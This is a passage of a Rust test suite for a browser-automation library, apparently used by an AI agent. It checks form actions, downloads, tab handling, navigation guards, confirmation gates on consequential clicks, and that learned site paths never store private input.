    let opened = session.navigate(None, &fx.url("/links"), false).await.unwrap();
    let bad = ref_of(&opened.text, "link \"Bad link\"");
    let result = act(&session, Action::Click, &bad).await.unwrap();
    assert!(result.contains("Blocked loading https://blocked.test/x"), "{result}");
    assert!(session.page(None).unwrap().origin.starts_with("http://127.0.0.1"));
}

#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn select_check_upload_and_download() {
    let Some(fx) = Fixture::new().await else { return };
    let session = fx.session().await;
    let opened = session.navigate(None, &fx.url("/form"), false).await.unwrap();
    let size = ref_of(&opened.text, "combobox \"Size\"");
    let selected = act(&session, Action::Select(vec!["Large".into()]), &size).await.unwrap();
    assert!(selected.contains("size l"), "{selected}");
    let agree = ref_of(&opened.text, "checkbox \"Agree\"");
    act(&session, Action::Check(true), &agree).await.unwrap();
    let again = act(&session, Action::Check(true), &agree).await.unwrap();
    assert!(again.contains("already checked"), "{again}");
    let file = fx.dir.path().join("cv.pdf");
    std::fs::write(&file, b"%PDF").unwrap();
    let attachment = ref_of(&opened.text, "Attachment");
    let uploaded = act(&session, Action::Upload(vec![file]), &attachment).await.unwrap();
    assert!(uploaded.contains("file cv.pdf"), "{uploaded}");

    let opened = session.navigate(None, &fx.url("/download"), false).await.unwrap();
    let link = ref_of(&opened.text, "Get report");
    let mut result = act(&session, Action::Click, &link).await.unwrap();
    for _ in 0..20 {
        if result.contains("Downloaded") {
            break;
        }
        tokio::time::sleep(Duration::from_millis(200)).await;
        result = session.snapshot(&SnapshotRequest::default()).await.unwrap().text;
    }
    assert!(result.contains("Downloaded"), "{result}");
    let saved = std::fs::read_to_string(fx.dir.path().join("downloads").join("report.txt")).unwrap();
    assert_eq!(saved, "downloaded text");
}

#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn clicks_never_open_what_would_cover_the_screen() {
    let Some(fx) = Fixture::new().await else { return };
    let session = fx.session().await;
    let opened = session.navigate(None, &fx.url("/form"), false).await.unwrap();

    let size = ref_of(&opened.text, "combobox \"Size\"");
    let refused = act(&session, Action::Click, &size).await.unwrap_err().to_string();
    assert!(refused.contains("Use select"), "{refused}");
    let tint = ref_of(&opened.text, "Tint");
    let refused = act(&session, Action::Click, &tint).await.unwrap_err().to_string();
    assert!(refused.contains("color picker"), "{refused}");

    // The page's file chooser goes no further than the tab, and the agent hears of it.
    let attachment = ref_of(&opened.text, "Attachment");
    let clicked = act(&session, Action::Click, &attachment).await.unwrap();
    assert!(clicked.contains("Use upload"), "{clicked}");
    // Only around its actions: nothing is left to say afterwards, and upload still works.
    let file = fx.dir.path().join("cv.pdf");
    std::fs::write(&file, b"%PDF").unwrap();
    let uploaded = act(&session, Action::Upload(vec![file]), &attachment).await.unwrap();
    assert!(uploaded.contains("file cv.pdf") && !uploaded.contains("Use upload"), "{uploaded}");
}

#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn two_sessions_share_one_browser_and_its_cookies_but_not_tabs() {
    let Some(fx) = Fixture::new().await else { return };
    let a = fx.session().await;
    let b = fx.session().await;
    a.navigate(None, &fx.url("/set-cookie"), false).await.unwrap();
    b.navigate(None, &fx.url("/login"), false).await.unwrap();
    assert_eq!(a.tabs().len(), 1);
    assert_eq!(b.tabs().len(), 1);
    assert_ne!(a.tabs()[0].target_id, b.tabs()[0].target_id);
    let seen = b.navigate(None, &fx.url("/cookie"), false).await.unwrap();
    assert!(seen.text.contains("cookie=her=shared"), "{}", seen.text);
    // The pool hands out the same browser.
    let first = fx.pool.acquire(&fx.config).await.unwrap();
    let second = fx.pool.acquire(&fx.config).await.unwrap();
    assert!(Arc::ptr_eq(&first, &second));
}

#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_browser_closes_with_its_last_session_and_starts_again() {
    let Some(fx) = Fixture::new().await else { return };
    let session = fx.session().await;
    session.navigate(None, &fx.url("/login"), false).await.unwrap();
    drop(session);
    // Right away: the pool waits for the old process to let go of the profile.
    let session = fx.session().await;
    let opened = session.navigate(None, &fx.url("/welcome"), false).await.unwrap();
    assert!(opened.text.contains("Welcome back"));
    assert!(!opened.text.contains("temporary profile"), "{}", opened.text);
}

#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn inactive_tab_activates_for_screenshot_and_act_and_recovers_after_closing_all_tabs() {
    let Some(fx) = Fixture::new().await else { return };
    let session = fx.session().await;

    // Open tab 1 on /login, then open tab 2 on /welcome so tab 1 becomes an inactive background tab.
    let login = session.navigate(None, &fx.url("/login"), false).await.unwrap();
    let tab1 = login.tab.clone();
    let email = ref_of(&login.text, "textbox \"Email\"");
    let button = ref_of(&login.text, "button \"Continue\"");

    let tab2 = session.open_tab().await.unwrap();
    session.navigate(Some(&tab2.id), &fx.url("/welcome"), false).await.unwrap();

    // Screenshot and act directly on inactive tab 1: activateTarget brings it live and both succeed.
    let (img, mime, shot) = session.screenshot(Some(&tab1), false, None).await.unwrap();
    assert_eq!(mime, "image/jpeg");
    assert!(img.starts_with(b"\xff\xd8\xff"), "expected JPEG screenshot bytes");
    assert_eq!(shot.tab, tab1);

    let filled = act(&session, Action::Fill("ada@example.com".into()), &email).await.unwrap();
    assert!(filled.contains("ada@example.com"), "{filled}");
    let submitted = act(&session, Action::Click, &button).await.unwrap();
    assert!(submitted.contains("Welcome back"), "{submitted}");

    // Closing every tab in the session still lets the next navigate open a fresh tab cleanly.
    for t in session.tabs() {
        session.close_tab(&t.id).await.unwrap();
    }
    assert!(session.tabs().is_empty());
    let reopened = session.navigate(None, &fx.url("/welcome"), false).await.unwrap();
    assert!(reopened.text.contains("Welcome back"), "{}", reopened.text);
}

/// A local correctness matrix. Each case independently checks what the page received.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
#[ignore = "230 local browser workflows, run separately from the fast suite"]
async fn workflow_matrix() {
    let fx = Fixture::new().await.expect("requires Chrome");
    let session = fx.session().await;
    let mut failed = Vec::new();
    for (kind, count) in [
        ("search", 30), ("cart", 35), ("office", 30), ("draft", 25),
        ("issues", 25), ("sheet", 25), ("form", 35), ("recovery", 25),
    ] {
        let mut times = Vec::new();
        let mut passed = 0;
        for i in 0..count {
            let started = std::time::Instant::now();
            let result = tokio::time::timeout(Duration::from_secs(30), workflow(&fx, &session, kind, i)).await;
            if matches!(result, Ok(Ok(true))) {
                passed += 1;
            } else {
                failed.push(format!("{kind}-{i}: {result:?}"));
            }
            times.push(started.elapsed().as_millis());
        }
        times.sort_unstable();
        let metrics = serde_json::json!({"kind":kind, "passed":passed, "total":count,
            "p50_ms":times[count/2], "p95_ms":times[(count*95).div_ceil(100)-1], "tabs":session.tabs().len()});
        eprintln!("workflow_matrix {metrics}");
        assert_eq!(session.tabs().len(), 1);
    }
    assert!(failed.is_empty(), "{failed:?}");
}

async fn workflow(fx: &Fixture, session: &BrowserSession, kind: &str, i: usize) -> Result<bool, BrowserError> {
    let mut page = session.navigate(None, &fx.url(&format!("/workflows?{kind}-{i}")), false).await?;
    let id = format!("Record [{i}]");
    let value = format!("Topic {i}");
    let (label, expected) = match kind {
        "cart" => (id, format!("cart{i}/34")),
        "issues" => (id, format!("issues{i}/35")),
        "sheet" => (id, format!("Row {i}")),
        "recovery" => {
            if act(session, Action::Click, &ref_of(&page.text, "Continue")).await.is_ok() {
                return Ok(false);
            }
            page = session.snapshot(&SnapshotRequest::default()).await?;
            (format!("Resume {i}"), format!("Recovered {i}"))
        }
        _ => {
            let (field, submit) = match kind {
                "search" => ("Search", "Read"),
                "draft" => ("Subject", "Save draft"),
                "office" => ("Filename", "Confirm"),
                "form" => {
                    act(session, Action::Check(true), &ref_of(&page.text, "Agree")).await?;
                    ("Code", "Submit")
                }
                _ => unreachable!(),
            };
            act(session, Action::Fill(value.clone()), &ref_of(&page.text, field)).await?;
            if kind == "office" {
                act(session, Action::Click, &ref_of(&page.text, "Rename")).await?;
                page = session.snapshot(&SnapshotRequest::default()).await?;
            }
            (submit.into(), value)
        }
    };
    act(session, Action::Click, &ref_of(&page.text, &label)).await?;
    Ok(session.snapshot(&SnapshotRequest::default()).await?.title == expected)
}

#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn opted_in_slow_site_gets_more_time_on_the_next_action_only() {
    let Some(fx) = Fixture::new().await else { return };
    let root = fx.dir.path().join("browser");
    her_browser::experience::set(&root, &fx.base, Some(true)).unwrap();
    let session = fx.session().await;
    let page = session.navigate(None, &fx.url("/requests"), false).await.unwrap();
    let slow = ref_of(&page.text, "Slow");
    let first = act(&session, Action::Click, &slow).await.unwrap();
    assert!(first.contains("1 pending"), "{first}");
    let next = act(&session, Action::Click, &slow).await.unwrap();
    assert!(next.contains("GET 200") && !next.contains("1 pending"), "{next}");
    let sites = her_browser::experience::list(&root).unwrap();
    assert_eq!(sites[&fx.base].settled_with_extra_time, 1);
    her_browser::experience::clear(&root).unwrap();
    assert!(her_browser::experience::list(&root).unwrap().is_empty());
}

#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
#[ignore = "manual continuous run; set HER_TEST_BROWSER_SOAK_SECONDS to 28800 or 86400"]
async fn browser_soak() {
    let fx = Fixture::new().await.expect("requires Chrome");
    let mut session = fx.session().await;
    let seconds = std::env::var("HER_TEST_BROWSER_SOAK_SECONDS").unwrap_or_else(|_| "60".into()).parse::<u64>().unwrap();
    assert!(seconds > 0);
    let start = std::time::Instant::now();
    let mut cycles = 0;
    while start.elapsed().as_secs() < seconds {
        tokio::time::timeout(Duration::from_secs(45), async {
            let i = cycles % 25;
            for kind in ["sheet", "form", "recovery"] {
                assert!(workflow(&fx, &session, kind, i).await.unwrap(), "{kind} cycle {cycles}");
            }
            let tab = session.open_tab().await.unwrap();
            session.navigate(Some(&tab.id), &fx.url("/handoff"), false).await.unwrap();
            let (lease, _, _, mut frames) = session.start_live_view(Some(&tab.id), 640, 480, 70).await.unwrap();
            assert!(frames.recv().await.is_some());
            session.stop_live_view(&lease).await;
            session.close_tab(&tab.id).await.unwrap();
            assert_eq!(session.tabs().len(), 1);
        }).await.expect("cycle stalled");
        cycles += 1;
        if cycles.is_multiple_of(10) {
            eprintln!("soak cycles={cycles} elapsed_s={} tabs={}", start.elapsed().as_secs(), session.tabs().len());
        }
        if cycles.is_multiple_of(100) {
            drop(session);
            session = fx.session().await;
        }
    }
    eprintln!("soak completed cycles={cycles} elapsed_s={}", start.elapsed().as_secs());
}

#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
#[ignore = "read-only external HTTPS pages, outside deterministic CI"]
async fn public_read_only() {
    let fx = Fixture::new().await.expect("requires Chrome");
    struct Public;
    #[async_trait]
    impl NavigationGuard for Public {
        async fn check_request(&self, url: &Url) -> Result<(), String> {
            if url.scheme() == "https" && her_browser::policy::classify_url(url).await == her_browser::policy::AddressClass::Public {
                return Ok(());
            }
            Err("Only public HTTPS pages are allowed".into())
        }
        fn check_address(&self, url: &Url, ip: IpAddr) -> Result<(), String> {
            use her_browser::policy::{AddressClass, classify_ip};
            // As in KernelGuard, Chrome may report the local HTTPS proxy as the peer.
            // The URL itself must have passed the public DNS check above.
            match classify_ip(ip) {
                AddressClass::Public => Ok(()),
                AddressClass::Loopback if url.scheme() == "https" => Ok(()),
                _ => Err("Unexpected address for public document".into()),
            }
        }
    }
    let session = fx.with_guard(Arc::new(Public)).await;
    let mut failed = Vec::new();
    for (url, needle) in [
        ("https://developer.mozilla.org/en-US/docs/Web/JavaScript", "JavaScript"),
        ("https://www.iana.org/domains/reserved", "Reserved Domains"),
        ("https://www.w3.org/TR/WCAG22/", "Web Content Accessibility Guidelines"),
        ("https://www.rfc-editor.org/rfc/rfc9110.html", "HTTP Semantics"),
        ("https://doc.rust-lang.org/book/", "The Rust Programming Language"),
        ("https://docs.python.org/3/", "Python"),
    ] {
        let url = Url::parse(url).unwrap();
        if her_browser::policy::classify_url(&url).await != her_browser::policy::AddressClass::Public {
            failed.push(url);
            continue;
        }
        match session.navigate(None, &url, false).await {
            Ok(page) if page.url == url.as_str() && page.text.contains(needle) => {
                eprintln!("public_read_only {url} matched=true");
            }
            Ok(page) => {
                eprintln!("public_read_only {url} matched=false same_url={}", page.url == url.as_str());
                failed.push(url);
            }
            Err(error) => {
                eprintln!("public_read_only {url} {error}");
                failed.push(url);
            }
        }
    }
    assert!(failed.is_empty(), "No verified match for {failed:?}");
}

#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn site_paths_use_fresh_targets_and_never_persist_page_data() {
    let Some(fx) = Fixture::new().await else { return };
    let root = fx.dir.path().join("browser");
    let session = fx.session().await;
    let url = fx.url("/learn?secret-query");
    for enabled in [false, true] {
        if enabled { her_browser::paths::set(&root, &fx.base, Some(true)).unwrap(); }
        let opened = session.navigate(None, &url, false).await.unwrap();
        let menu = ref_of(&opened.text, "Menu");
        let result = act(&session, Action::Click, &menu).await.unwrap();
        assert!(her_browser::paths::list(&root).unwrap().values().all(|s| s.descriptions().is_empty()));
        let reports = ref_of(&result, "Reports");
        act(&session, Action::Click, &reports).await.unwrap();
        assert_eq!(her_browser::paths::list(&root).unwrap().is_empty(), !enabled);
    }
    drop(session);
    let session = fx.session().await;
    let opened = session.navigate(None, &url, false).await.unwrap();
    let menu = ref_of(&opened.text, "Menu");
    assert!(opened.text.contains(&format!("Current matching ref: {menu}.")), "{}", opened.text);
    let result = act(&session, Action::Click, &menu).await.unwrap();
    let reports = ref_of(&result, "Reports");
    assert!(result.contains(&format!("Current matching ref: {reports}.")), "{result}");
    let saved = std::fs::read_to_string(root.join("navigation-paths.json")).unwrap();
    assert!(!saved.contains("secret") && !saved.contains("private") && !saved.contains("ref"), "{saved}");
    her_browser::paths::set(&root, &fx.base, Some(false)).unwrap();
    assert!(!session.snapshot(&SnapshotRequest::default()).await.unwrap().text.contains("Current matching ref"));
    her_browser::paths::set(&root, &fx.base, Some(true)).unwrap();
    for path in ["/ambiguous", "/sensitive-menu"] {
        let page = session.navigate(None, &fx.url(path), false).await.unwrap();
        assert!(!page.text.contains("Current matching ref"), "{}", page.text);
    }
    for _ in 0..2 {
        let page = session.navigate(None, &fx.url("/changed-menu"), false).await.unwrap();
        act(&session, Action::Click, &ref_of(&page.text, "Menu")).await.unwrap();
    }
    assert!(her_browser::paths::list(&root).unwrap()[&fx.base].descriptions().is_empty());
    her_browser::paths::set(&root, &fx.base, None).unwrap();
    assert!(her_browser::paths::list(&root).unwrap().is_empty());
}


#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn site_paths_learn_cross_page_form_and_modal_branches_without_recording_literals() {
    let Some(fx) = Fixture::new().await else { return };
    let root = fx.dir.path().join("browser");
    her_browser::paths::set(&root, &fx.base, Some(true)).unwrap();
    for (run, last) in ["检查色彩", "对比尺寸", "检查色彩"].into_iter().enumerate() {
        let session = fx.session().await;
        session.navigate(None, &fx.url("/studio"), false).await.unwrap();
        for (i, (name, action)) in [
            ("创作工作台", Action::Click),
            ("Start workspace Ω", Action::Click),
            ("项目代号", Action::Fill(format!("private-number-{run}"))),
            ("Output variant", Action::Select(vec!["private-choice".into()])),
            ("仅在内网显示", Action::Check(true)),
            ("生成样张", Action::Click),
            (last, Action::Click),
        ].into_iter().enumerate() {
            let page = session.snapshot(&SnapshotRequest::default()).await.unwrap();
            let target = ref_of(&page.text, name);
            if run > 0 && i < 6 {
                assert!(page.text.contains(&format!("Current matching ref: {target}.")), "step {i}: {}", page.text);
            }
            if run == 2 && i == 6 {
                assert!(!page.text.contains("Current matching ref:"), "ambiguous branch: {}", page.text);
            }
            act(&session, action, &target).await.unwrap();
        }
        let result = session.snapshot(&SnapshotRequest::default()).await.unwrap();
        assert_eq!(result.title, if run == 1 { "compared" } else { "inspected" });
        let routes = her_browser::paths::list(&root).unwrap()[&fx.base].descriptions();
        assert_eq!(routes.len(), if run == 0 { 1 } else { 2 }, "{routes:?}");
        assert!(routes.iter().all(|r| r.matches(" → ").count() >= 6 && r.contains("Fill") && r.contains("Select") && r.contains("Check")), "{routes:?}");
        if run == 2 { assert!(routes.iter().any(|r| r.contains("×2")), "{routes:?}"); }
    }
    let saved = std::fs::read_to_string(root.join("navigation-paths.json")).unwrap();
    for secret in ["private", "custom-upload", "workspace", "项目代号", "检查色彩", "token=", "ref="] {
        assert!(!saved.contains(secret), "unexpected stored text: {secret}");
    }
}


#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn text_wait_follows_dom_changes_and_checks_real_absence() {
    let Some(fx) = Fixture::new().await else { return };
    let session = fx.session().await;
    for condition in [WaitFor::Text("ready-now".into()), WaitFor::TextGone("pending".into())] {
        let page = session.navigate(None, &fx.url("/wait-events"), false).await.unwrap();
        let target = ref_of(&page.text, "Trigger");
        act(&session, Action::Click, &target).await.unwrap();
        let started = std::time::Instant::now();
        let result = session.wait(None, &condition, Duration::from_secs(2)).await.unwrap();
        eprintln!("text wait elapsed {:?}", started.elapsed());
        assert!(result.text.contains("condition was met"), "{}", result.text);
    }
    for condition in [WaitFor::Text("absent".into()), WaitFor::TextGone("ready-now".into())] {
        let result = session.wait(None, &condition, Duration::from_millis(40)).await.unwrap();
        assert!(result.text.contains("condition was not met"), "{}", result.text);
    }
}


#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn site_paths_reuse_keyboard_and_hover_steps_with_new_input() {
    let Some(fx) = Fixture::new().await else { return };
    let root = fx.dir.path().join("browser");
    her_browser::paths::set(&root, &fx.base, Some(true)).unwrap();
    let session = fx.session().await;
    let opened = session.navigate(None, &fx.url("/lookup-failure"), false).await.unwrap();
    let menu = act(&session, Action::Click, &ref_of(&opened.text, "Pick project")).await.unwrap();
    act(&session, Action::Click, &ref_of(&menu, "Read project")).await.unwrap();
    assert!(her_browser::paths::list(&root).unwrap()[&fx.base].descriptions().is_empty());
    for value in ["confidential", "different"] {
        let opened = session.navigate(None, &fx.url("/lookup"), false).await.unwrap();
        let field = ref_of(&opened.text, "Lookup term");
        let typed = act(&session, Action::Type(value.into()), &field).await.unwrap();
        let submitted = act(&session, Action::Press("Enter".into()), &field).await.unwrap();
        let result = act(&session, Action::Hover, &ref_of(&submitted, "Show matches")).await.unwrap();
        let matched = ref_of(&result, "Inspect match");
        if value == "different" {
            assert!(typed.contains("Step 2: Enter"), "{typed}");
            assert!(submitted.contains("Step 3: Hover"), "{submitted}");
            assert!(result.contains(&format!("Current matching ref: {matched}.")), "{result}");
        }
        let opened = act(&session, Action::Click, &matched).await.unwrap();
        let routes = her_browser::paths::list(&root).unwrap()[&fx.base].descriptions();
        assert!(routes.iter().any(|r| r.matches(" → ").count() >= 3), "{routes:?} {opened}");
    }
    let saved = std::fs::read_to_string(root.join("navigation-paths.json")).unwrap();
    assert!(!saved.contains("confidential") && !saved.contains("different"));
}

#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn named_tasks_bind_new_values_and_stop_on_changes_or_revocation() {
    let Some(fx) = Fixture::new().await else { return };
    let root = fx.dir.path().join("browser");
    her_browser::paths::set(&root, &fx.base, Some(true)).unwrap();
    let session = fx.session().await;
    session.navigate(None, &fx.url("/studio"), false).await.unwrap();
    for (label, action) in [
        ("创作工作台", Action::Click),
        ("Start workspace Ω", Action::Click),
        ("项目代号", Action::Fill("private-original".into())),
        ("Output variant", Action::Select(vec!["private-choice".into()])),
        ("仅在内网显示", Action::Check(true)),
        ("生成样张", Action::Click),
        ("检查色彩", Action::Click),
    ] {
        let page = session.snapshot(&SnapshotRequest::default()).await.unwrap();
        act(&session, action, &ref_of(&page.text, label)).await.unwrap();
    }
    let page = session.page(None).unwrap();
    assert!(session.remember_task(&page, "inspect", 6, vec![]).await.is_err());
    assert!(session.remember_task(&page, "inspect", 7, vec!["a".into(), "a".into()]).await.is_err());
    session.remember_task(&page, "inspect", 7, vec!["project".into(), "format".into()]).await.unwrap();
    let session = fx.session().await;
    let cancel = CancellationToken::new();
    let values = || std::collections::BTreeMap::from([
        ("project".into(), vec!["private-new".into()]),
        ("format".into(), vec!["First".into()]),
    ]);
    for mode in ["run", "drift", "disable", "cancel"] {
        let start = session.navigate(None, &fx.url("/studio"), false).await.unwrap();
        assert!(start.text.contains("inspect:") && start.text.contains("Fill(project)"), "{}", start.text);
        let page = session.page(None).unwrap();
        assert!(session.plan_task(&page, "inspect", Default::default()).is_err());
        assert!(session.plan_task(&page, "compare", values()).is_err());
        let plan = session.plan_task(&page, "inspect", values()).unwrap();
        assert_eq!(plan.actions().len(), 7);
        for i in 0..7 {
            let page = session.page(None).unwrap();
            if i == 2 && mode != "run" {
                match mode {
                    "drift" => { session.eval(&page, "document.querySelector('input').setAttribute('aria-label','Other')").await.unwrap(); }
                    "disable" => {
                        her_browser::paths::set(&root, &fx.base, Some(false)).unwrap();
                        her_browser::paths::set(&root, &fx.base, Some(true)).unwrap();
                    }
                    _ => cancel.cancel(),
                }
                assert!(session.replay_step(&page, &plan, i, &cancel).await.is_err());
                let now = session.snapshot(&SnapshotRequest::default()).await.unwrap();
                assert!(!now.text.contains("private-new"), "{}", now.text);
                break;
            }
            let report = session.replay_step(&page, &plan, i, &cancel).await.unwrap_or_else(|err| panic!("step {i}: {err}"));
            if i == 2 { assert!(report.text.contains("private-new"), "{}", report.text); }
            if i == 6 { assert_eq!(report.title, "inspected"); }
        }
    }
    let saved = std::fs::read_to_string(root.join("navigation-paths.json")).unwrap();
    for secret in ["private", "custom-upload", "workspace", "项目代号", "检查色彩", "token=", "ref="] {
        assert!(!saved.contains(secret), "unexpected stored text: {secret}");
    }
}

#[cfg(unix)]
#[path = "chrome/paired.rs"]
mod paired;

async fn confirmed_click(session: &BrowserSession, reference: &str) -> String {
    let place = Place::Element(session.element(reference).await.unwrap());
    let cancel = CancellationToken::new();
    assert!(session.act(&Action::Click, &place, &cancel).await.is_err());
    let approval = session.action_confirmation(&Action::Click, &place).await.unwrap().unwrap();
    session.act_confirmed(&Action::Click, &place, &cancel, Some(&approval)).await.unwrap().text
}

#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn consequential_controls_are_rechecked_after_hover_and_on_implicit_submit() {
    let Some(fx) = Fixture::new().await else { return };
    let session = fx.session().await;
    let page = session.navigate(None, &fx.url("/guard"), false).await.unwrap();
    let preview = ref_of(&page.text, "Preview");
    let field = ref_of(&page.text, "Name");
    let delete = ref_of(&page.text, "删除账户");
    let list = ref_of(&page.text, "Speed");
    let cancel = CancellationToken::new();
    let point = Place::Point { page: session.page(None).unwrap(), x: 45., y: 26. };
    assert!(session.action_confirmation(&Action::Click, &point).await.unwrap().is_none());
    assert!(session.act(&Action::Click, &point, &cancel).await.is_err());
    let approval = session.action_confirmation(&Action::Click, &point).await.unwrap().unwrap();
    assert!(approval.contains("Publish"));
    assert!(act(&session, Action::Click, &preview).await.is_err());
    assert!(act(&session, Action::Press("Enter".into()), &field).await.is_err());
    let other = Place::Element(session.element(&delete).await.unwrap());
    assert!(session.act_confirmed(&Action::Click, &other, &cancel, Some(&approval)).await.is_err());
    assert!(session.act_confirmed(&Action::DoubleClick, &point, &cancel, Some(&approval)).await.is_err());
    assert_eq!(session.snapshot(&SnapshotRequest::default()).await.unwrap().title, "Guard");
    let info = act(&session, Action::Press("ArrowDown".into()), &list).await.unwrap();
    assert!(info.contains("Enter saves.") && info.contains(r#""selected":["Standard"]"#), "{info}");
}
